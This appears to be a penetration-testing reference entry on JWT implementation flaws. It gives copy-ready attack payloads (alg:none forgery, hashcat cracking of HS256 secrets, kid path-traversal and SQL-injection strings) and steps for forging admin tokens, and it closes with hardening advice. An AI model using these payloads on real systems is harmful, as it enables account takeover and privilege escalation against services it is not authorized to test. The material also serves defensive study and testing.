---
title: JWT Implementation Flaws (alg:none / Weak Keys / Predictable / kid Injection)
cve: None (implementation flaw)
severity: high
cvss: 8.1
product: In-house Web/App backends (JJWT, java-jwt, PyJWT, etc.)
versions: Any
ports: 80, 443
keywords: jwt, alg none, hmac, hashcat 16500, kid, unauthorized access, privilege escalation
verified: false
sources: Compiled from public materials (business logic / implementation / configuration flaw category, no CVE; references at end of document)
---

## Fingerprinting

- Request header `Authorization: Bearer eyJ...`, or Cookie `token=`;
- Decoding the payload reveals something like `{"alg":"HS256","uid":123,"role":"user"}`.

## Prerequisites

- A regular account + the ability to modify your own requests.

## PoC

```bash
# Decode
python3 -c "import base64,sys;print(base64.urlsafe_b64decode(sys.argv[1]+'=='))" <payload>

# 1) alg:none —— remove the signature
#    Change header to {"alg":"none","typ":"JWT"}, change uid/role in payload, leave signature segment empty

# 2) HS256 weak key brute force
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
#   Common secrets: secret, jwtSecret, xxx2024, company domain, 123456

# 3) kid injection (server uses kid to locate key file)
{"alg":"HS256","kid":"../../../../dev/null"}   → sign with empty key
{"alg":"HS256","kid":"key' UNION SELECT 'known'--"}  → SQL injection to retrieve key

# 4) Predictable: sub/iat in payload are timestamps, or token = md5(uid)
```

## Exploitation Steps

1. Decode the token and record claims such as `uid`, `role`, `tenant`, `agentId`.
2. Try in order: none → weak key → kid injection → predictable; any success means you can forge any user.
3. Change `role=admin` / `uid=1` and replay, observing whether you gain admin panel access or read other users' data (combine with `api-idor-bola.md`).
4. If the server only verifies the signature but not expiration (`exp`), old tokens can be reused indefinitely.
5. Evidence: original token (tail segment may be redacted) + response after forgery.

## Remediation and Mitigation (Hardening)

- Use strong random keys (≥32 bytes) with regular rotation; prefer RS256/ES256 and pin the public key.
- Server must enforce an `alg` whitelist (reject `none`) and validate `exp`/`iat`/`aud`/`iss`.
- `kid` should only allow whitelisted key names; forbid path concatenation/SQL; never expose keys to the frontend.
- Short-lived tokens + refresh tokens; require secondary verification for sensitive operations.

## References

- OWASP JWT Cheat Sheet; PortSwigger JWT attack series.
